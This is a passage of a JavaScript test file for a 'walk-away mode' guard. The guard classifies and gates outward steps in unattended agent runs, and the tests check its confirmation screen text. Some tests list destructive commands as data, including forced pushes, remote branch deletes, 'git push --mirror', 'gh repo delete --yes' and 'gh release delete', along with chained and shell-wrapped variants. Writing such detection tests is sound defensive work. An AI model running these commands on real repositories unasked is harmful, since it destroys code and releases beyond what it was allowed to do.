    assert.ok(!r.stdout.includes(fx.sid));
  } finally { fx.cleanup(); }
});

test("CLI: propose takes items of exact commands and prints the screen; no command writes the named list", () => {
  const fx = F.fixture();
  try {
    F.linkVercel(fx);
    const r = F.cli(fx, ["propose", "--items", JSON.stringify([{ command: "vercel --prod" }])]);
    assert.strictEqual(r.status, 0, r.stderr);
    assert.ok(r.stdout.includes("Walk-away mode: what may go out during this run") && r.stdout.includes("       vercel --prod"), r.stdout);
    assert.strictEqual(JSON.parse(fs.readFileSync(fx.proposal, "utf8")).items[0].command, "vercel --prod");
    for (const args of [["status"], ["report"], ["note", "--held", "1", "--check", "a", "--why", "b"], ["named"], ["write-named", "--items", "[]"], ["answer", "OK"]]) {
      F.cli(fx, args);
      assert.ok(!fs.existsSync(fx.named), `no named list after: ${args[0]}`);
    }
    const bad = F.cli(fx, ["propose", "--items", JSON.stringify([{ command: "vercel --prod", shows: "x" }])]);
    assert.notStrictEqual(bad.status, 0);
  } finally { fx.cleanup(); }
});

test("CLI: the --ttl value lands in the proposal; the screen shows the minutes of the live permission record", () => {
  const fx = F.fixture();
  try {
    fs.mkdirSync(path.join(fx.root, ".claude", "runtime"), { recursive: true });
    fs.writeFileSync(path.join(fx.root, ".claude", "runtime", "authorization.json"), JSON.stringify({ schema: "mc/auth/v1", expires_at: new Date(Date.now() + 90 * 60000).toISOString() }));
    const r = F.cli(fx, ["propose", "--items", "[]", "--ttl", "90"]);
    assert.strictEqual(r.status, 0, r.stderr);
    assert.strictEqual(JSON.parse(fs.readFileSync(fx.proposal, "utf8")).ttl_min, 90);
    assert.ok(/The local permissions last another 90 minutes./.test(r.stdout), r.stdout);
  } finally { fx.cleanup(); }
});

test("CLI: an unknown command or no command exits non-zero with a short message", () => {
  const fx = F.fixture();
  try {
    assert.notStrictEqual(F.cli(fx, ["frobnicate"]).status, 0);
    assert.notStrictEqual(F.cli(fx, []).status, 0);
  } finally { fx.cleanup(); }
});

const SECTION6 = [
  "Walk-away mode: what may go out during this run",
  "  Each step is taken only exactly as written, alone, from the folder shown. The same command with anything added, changed or wrapped is not this step.",
  "  What each step reaches was read just now, as shown. The files and settings among it are compared again when the step runs; if any has changed or cannot be read, the step is refused. What GitHub or the package registry answered is not asked again. If its owner changes one of these in the meantime, for example makes the repository public, the step is not stopped.",
  "  A step not on this list is not allowed. The guard refuses the forms it recognises: other pushes, publishes and deploys run as Bash-tool or PowerShell-tool commands. The run notes each one, carries on, and tells you at the end.",
  "  What it does not see: other agent sessions this run starts, preview deploys, a deploy started by one of the project's own scripts (npm run ...), shell functions and aliases from your profile, and other commands it does not know. Named steps are Bash-tool commands; the same step sent through the PowerShell tool is refused.",
  "  A branch push the screen does not name is not allowed while the mode is on; the guard refuses the forms it recognises.",
  "  These checks are the run's own steps and the release command's; this mode does not run them itself.",
  "  This list ends at the first of: /session:turbo --off, a new session, or 24 hours after you answer.",
  "  The local permissions are not switched on.",
  "  A run that shows you a different list than this one, and an answer given without reading it, are not caught.",
  '  Type "OK 2" to accept all 2, "OK 2 without 2" to drop items, or "none". A bare "OK" records nothing.',
];

test("screen: says the general sentences word for word, each on its own line, in order", () => {
  const fx = F.fixture();
  try {
    F.linkVercel(fx);
    const s = F.propose(fx, wa, ["git push origin main", "vercel --prod"]).screen;
    const lines = s.split("\n");
    let at = -1;
    for (const want of SECTION6) {
      const i = lines.indexOf(want);
      assert.ok(i > at, `missing or out of order: ${want}\n${s}`);
      at = i;
    }
    const flat = s.replace(/\s*\n\s*/g, " ");
    assert.ok(flat.includes("The run still keeps its checks that are not questions: nothing personal ships, anything public gets its security read first, tests pass before a landing, and a reviewer's hold holds its part."), s);
    assert.ok(flat.includes("Claude Code's own safety check reads only your own settings: this mode cannot answer for it, and a step it refuses is reported, never reworded."), s);
  } finally { fx.cleanup(); }
});

test("screen: each item shows its plain line first, then its exact command, then its folder", () => {
  const fx = F.fixture();
  try {
    F.linkVercel(fx);
    const out = F.propose(fx, wa, ["git push origin main", "vercel --prod"]);
    const lines = out.screen.split("\n");
    for (const it of out.proposal.items) {
      const i = lines.indexOf(`    ${it.n}. ${wa.plainLine(it)}`);
      assert.ok(i > 0, `${it.n}\n${out.screen}`);
      assert.strictEqual(lines[i + 1], `       ${it.command}`);
      assert.strictEqual(lines[i + 2], `       in ${it.cwd}`);
    }
  } finally { fx.cleanup(); }
});

test("screen: the sentences of the old allow side are gone, and nothing says a step cannot go out", () => {
  const fx = F.fixture();
  try {
    const s = F.propose(fx, wa, ["git push origin main"]).screen.replace(/\s*\n\s*/g, " ");
    for (const old of ["It recognises pushes, release publishing and deploys", "The ones the mode recognises are refused", "(starts: ", "the run is told to use the release command", "preview deploys (vercel or netlify without production)"]) {
      assert.ok(!s.includes(old), old);
    }
    assert.doesNotMatch(s, /cannot go out|can ?not go out|nothing (else )?(goes|will go|can go) out|never goes out|refuses every/i);
    assert.ok(s.includes("Beyond those forms, anything else rests on the run's instructions."), s);
    assert.ok(s.includes("are held as a first publish"), s);
  } finally { fx.cleanup(); }
});

test("screen: with nothing planned it says so, and the answer line asks for none", () => {
  const s = wa.screenText({ items: [], free: null }, {});
  assert.ok(s.includes("(nothing planned: no outward step is on the list)"), s);
  assert.ok(s.includes('Type "none" to switch the mode on with nothing named. A bare "OK" records nothing.'), s);
});

const writeAuth = (fx, minutesLeft, ttl = 60) => {
  fs.mkdirSync(path.join(fx.root, ".claude", "runtime"), { recursive: true });
  fs.writeFileSync(path.join(fx.root, ".claude", "runtime", "authorization.json"), JSON.stringify({ schema: "mc/auth/v1", scopes: ["manifest-edit"], ttl_min: ttl, granted_at: new Date().toISOString(), expires_at: new Date(Date.now() + minutesLeft * 60000).toISOString(), cadence: "speed" }));
};
const screenOf = (fx) => F.propose(fx, wa, ["git push origin main"], {}, { ttlMin: 45 }).screen;

test("screen: the end time is said as 24 hours after the answer, never a clock time worked out from the proposal", () => {
  const fx = F.fixture();
  try {
    const s = screenOf(fx);
    assert.ok(s.includes("or 24 hours after you answer."), s);
    assert.ok(!/\d{4}-\d{2}-\d{2}/.test(s) && !/\bUTC\b/.test(s), s);
  } finally { fx.cleanup(); }
});

test("screen: the permission minutes come from the live permission record, and an absent or ended record says they are not switched on", () => {
  const fx = F.fixture();
  try {
    assert.ok(screenOf(fx).includes("The local permissions are not switched on."), "no record");
    fs.rmSync(fx.proposal, { force: true });
    writeAuth(fx, 44.5, 90);
    const s = screenOf(fx);
    assert.ok(s.includes("The local permissions last another 45 minutes."), s);
    assert.ok(!s.includes("60 minutes") && !s.includes("--ttl sets it"), s);
    fs.rmSync(fx.proposal, { force: true });
    writeAuth(fx, -5);
    assert.ok(screenOf(fx).includes("The local permissions are not switched on."), "an ended record");
    fs.rmSync(fx.proposal, { force: true });
    fs.writeFileSync(path.join(fx.root, ".claude", "runtime", "authorization.json"), "{ not json");
    assert.ok(screenOf(fx).includes("The local permissions are not switched on."), "an unreadable record");
  } finally { fx.cleanup(); }
});

test("matchStep: pushes name the remote address and the destination branch", () => {
  const fx = F.fixture();
  try {
    const u = "https://git.example.invalid/owner/repo";
    const m = (c) => wa.matchStep(c, fx.root, fx.root);
    assert.deepStrictEqual(m("git push origin main"), { kind: "push-main", target: `${u} main` });
    assert.deepStrictEqual(m("git push -u origin main"), { kind: "push-main", target: `${u} main` });
    assert.deepStrictEqual(m("git push origin HEAD:main"), { kind: "push-main", target: `${u} main` });
    assert.deepStrictEqual(m("git push origin HEAD:refs/heads/main"), { kind: "push-main", target: `${u} main` });
    assert.deepStrictEqual(m("git push origin HEAD"), { kind: "push-main", target: `${u} main` }, "current branch is main");
    assert.deepStrictEqual(m("git push"), { kind: "push-main", target: `${u} main` });
    assert.deepStrictEqual(m("git push origin feature/x"), { kind: "push-branch", target: `${u} feature/x` });
    assert.deepStrictEqual(m("git push origin local:feature/x"), { kind: "push-branch", target: `${u} feature/x` });
    assert.deepStrictEqual(m("git push other main"), { kind: "push-main", target: "https://git.example.invalid/owner/other main" });
    assert.deepStrictEqual(m(`git push ${F.ORIGIN} main`), { kind: "push-main", target: `${u} main` });
  } finally { fx.cleanup(); }
});

test("matchStep: git -C selects the repository the push runs in, and a cd before it makes the target unresolvable", () => {
  const fx = F.fixture();
  const elsewhere = F.fixture();
  try {
    spawnSync("git", ["remote", "set-url", "origin", "https://git.example.invalid/owner/elsewhere.git"], { cwd: elsewhere.root });
    const target = "https://git.example.invalid/owner/elsewhere main";
    assert.deepStrictEqual(wa.matchStep(`git -C ${elsewhere.root.replace(/\\/g, "/")} push origin main`, fx.root, fx.root), { kind: "push-main", target });
    const afterCd = wa.matchStep(`cd ${elsewhere.root.replace(/\\/g, "/")} && git push origin main`, fx.root, fx.root);
    assert.strictEqual(afterCd.unresolved, true, "a folder changed earlier in the chain makes the push target unresolvable");
  } finally { fx.cleanup(); elsewhere.cleanup(); }
});

test("matchStep: the current branch comes from the git files, and a detached head counts as the default branch", () => {
  const fx = F.fixture({ branch: "topic" });
  try {
    assert.strictEqual(wa.matchStep("git push", fx.root, fx.root).kind, "push-branch");
    assert.strictEqual(wa.matchStep("git push origin HEAD", fx.root, fx.root).target, "https://git.example.invalid/owner/repo topic");
    fs.writeFileSync(path.join(fx.root, ".git", "HEAD"), "0123456789012345678901234567890123456789\n");
    assert.strictEqual(wa.matchStep("git push", fx.root, fx.root).kind, "push-main");
    assert.strictEqual(wa.matchStep("git push origin HEAD", fx.root, fx.root).kind, "push-main");
  } finally { fx.cleanup(); }
});

test("matchStep: a push target that cannot be resolved counts as push-main", () => {
  const fx = F.fixture();
  try {
    assert.strictEqual(wa.matchStep("git push nowhere feature", fx.root, fx.root).kind, "push-main");
    assert.strictEqual(wa.matchStep("git push origin refs/heads/*:refs/heads/*", fx.root, fx.root).kind, "push-main");
    const bare = F.fixture();
    try { fs.rmSync(path.join(bare.root, ".git"), { recursive: true, force: true }); assert.strictEqual(wa.matchStep("git push origin main", bare.root, bare.root).kind, "push-main"); } finally { bare.cleanup(); }
  } finally { fx.cleanup(); }
});

test("matchStep: tag pushes are recognised as tag pushes", () => {
  const fx = F.fixture();
  try {
    const u = "https://git.example.invalid/owner/repo";
    assert.deepStrictEqual(wa.matchStep("git push origin tag v1.0.0", fx.root, fx.root), { kind: "push-tag", target: `${u} tag:v1.0.0` });
    assert.deepStrictEqual(wa.matchStep("git push origin refs/tags/v1.0.0", fx.root, fx.root), { kind: "push-tag", target: `${u} tag:v1.0.0` });
    assert.deepStrictEqual(wa.matchStep("git push --tags origin", fx.root, fx.root), { kind: "push-tag", target: `${u} tag:*` });
    fs.mkdirSync(path.join(fx.root, ".git", "refs", "tags"), { recursive: true });
    fs.writeFileSync(path.join(fx.root, ".git", "refs", "tags", "v2.0.0"), "0123456789012345678901234567890123456789\n");
    assert.deepStrictEqual(wa.matchStep("git push origin v2.0.0", fx.root, fx.root), { kind: "push-tag", target: `${u} tag:v2.0.0` });
  } finally { fx.cleanup(); }
});

test("matchStep: forced pushes and remote deletes are recognised as outside kinds", () => {
  const fx = F.fixture();
  try {
    const k = (c) => (wa.matchStep(c, fx.root, fx.root) || {}).kind;
    assert.strictEqual(k("git push origin main --force"), "force-push");
    assert.strictEqual(k("git push --force-with-lease origin main"), "force-push");
    assert.strictEqual(k("git push -f origin main"), "force-push");
    assert.strictEqual(k("git push origin +main"), "force-push");
    assert.strictEqual(k("git push --delete origin feature"), "remote-delete");
    assert.strictEqual(k("git push origin :feature"), "remote-delete");
    assert.strictEqual(k("git push -d origin feature"), "remote-delete");
    assert.strictEqual(k("git push --mirror other"), "remote-delete");
    assert.strictEqual(k("gh repo delete owner/repo --yes"), "repo-delete");
    assert.strictEqual(k("gh release delete v1.0.0"), "release-delete");
  } finally { fx.cleanup(); }
});

test("matchStep: publish and deploy commands are recognised and name what they ship", () => {
  const fx = F.fixture();
  try {
    const m = (c) => wa.matchStep(c, fx.root, fx.root);
    assert.deepStrictEqual(m("gh release create v2.4.0 --notes x"), { kind: "publish", target: "2.4.0" });
    assert.deepStrictEqual(m("npm publish"), { kind: "publish", target: "2.4.0" });
    assert.deepStrictEqual(m("node scripts/mc/release-canonical.js --version 2.5.0 --apply"), { kind: "publish", target: "2.5.0" });
    assert.deepStrictEqual(m("node scripts/mc/release-canonical.js --version patch --apply"), { kind: "publish", target: "unknown" });
    assert.strictEqual(m("npm publish --dry-run"), null);
    assert.strictEqual(m("node scripts/mc/release-canonical.js --version 2.5.0"), null, "a run without --apply publishes nothing");
    assert.deepStrictEqual(m("vercel --prod"), { kind: "deploy", target: "vercel" });
    assert.deepStrictEqual(m("npx vercel deploy --prod"), { kind: "deploy", target: "vercel" });
    assert.deepStrictEqual(m("netlify deploy --prod"), { kind: "deploy", target: "netlify" });
    assert.deepStrictEqual(m("fly deploy"), { kind: "deploy", target: "fly" });
    assert.deepStrictEqual(m("flyctl deploy --remote-only"), { kind: "deploy", target: "fly" });
    assert.deepStrictEqual(m("wrangler deploy"), { kind: "deploy", target: "wrangler" });
    assert.deepStrictEqual(m("wrangler publish"), { kind: "deploy", target: "wrangler" });
    assert.deepStrictEqual(m("firebase deploy --only hosting"), { kind: "deploy", target: "firebase" });
    assert.strictEqual(m("vercel"), null, "a preview deploy is not a production deploy");
    assert.strictEqual(m("netlify deploy"), null);
  } finally { fx.cleanup(); }
});

test("matchStep: commands that only mention a step, or read, are not steps", () => {
  const fx = F.fixture();
  try {
    for (const c of ['echo "git push origin main"', 'git commit -m "git push origin main; vercel --prod"', "git log --oneline", "git status", "ls -la", "cat notes.txt | grep publish", "git remote -v"]) {
      assert.strictEqual(wa.matchStep(c, fx.root, fx.root), null, c);
    }
  } finally { fx.cleanup(); }
});

test("matchStep: a step inside a chain, a shell wrapper or a variable prefix is still recognised", () => {
  const fx = F.fixture();
  try {
    const u = "https://git.example.invalid/owner/repo";
    assert.strictEqual(wa.matchStep("git add x && git commit -m y && git push origin main", fx.root, fx.root).target, `${u} main`);
    assert.strictEqual(wa.matchStep('bash -c "git push origin main"', fx.root, fx.root).target, `${u} main`);
    assert.strictEqual(wa.matchStep("FOO=1 git push origin main", fx.root, fx.root).target, `${u} main`);
    assert.strictEqual(wa.matchStep("git -c core.x=1 push origin main", fx.root, fx.root).target, `${u} main`);
    assert.strictEqual(wa.matchStep("ls; vercel --prod", fx.root, fx.root).kind, "deploy");
  } finally { fx.cleanup(); }
});

test("a text search of scripts/ finds the named-list and folder names only in walkaway.js, its tests and its fixture", () => {
  const root = path.resolve(__dirname, "..");
  const hits = [];
  (function walk(dir) {
    for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
      if (e.name === "node_modules" || e.name.startsWith(".git")) continue;
      const p = path.join(dir, e.name);
      if (e.isDirectory()) { walk(p); continue; }
      if (!/\.(js|cjs|mjs|json|sh|ps1)$/.test(e.name)) continue;
      if (/\.test\.js$/.test(e.name) || e.name === "walkaway.fixture.js" || e.name === "walkaway.js") continue;
      const text = fs.readFileSync(p, "utf8");
      if (/named\.json|runtime[\\/]+walkaway|\.proposal\.json|\.outward\.jsonl/.test(text)) hits.push(path.relative(root, p));
    }
  })(root);
  assert.deepStrictEqual(hits, []);
});

test("apply --off removes this folder's named lists and proposals, and leaves other files alone", () => {
  const fx = F.fixture();
  try {
    fs.writeFileSync(path.join(fx.root, ".claude", "settings.json"), "{}\n");
    fs.mkdirSync(fx.dir, { recursive: true });
    for (const f of ["a.named.json", "b.named.json", "a.proposal.json", "a.outward.jsonl"]) fs.writeFileSync(path.join(fx.dir, f), "{}");
    const r = spawnSync(process.execPath, [path.join(__dirname, "apply.js"), "--off"], { cwd: fx.root, env: { ...process.env, CLAUDE_PROJECT_DIR: fx.root }, encoding: "utf8", windowsHide: true });
    assert.strictEqual(r.status, 0, r.stderr);
    assert.deepStrictEqual(fs.readdirSync(fx.dir).sort(), ["a.outward.jsonl", "b.outward.jsonl"]);
    assert.ok(/switched-off/.test(fs.readFileSync(path.join(fx.dir, "b.outward.jsonl"), "utf8")));
  } finally { fx.cleanup(); }
});

test("apply.js source starts no process", () => {
  const src = fs.readFileSync(path.join(__dirname, "apply.js"), "utf8");
  assert.ok(!/child_process|spawnSync|execSync|execFileSync/.test(src));
});
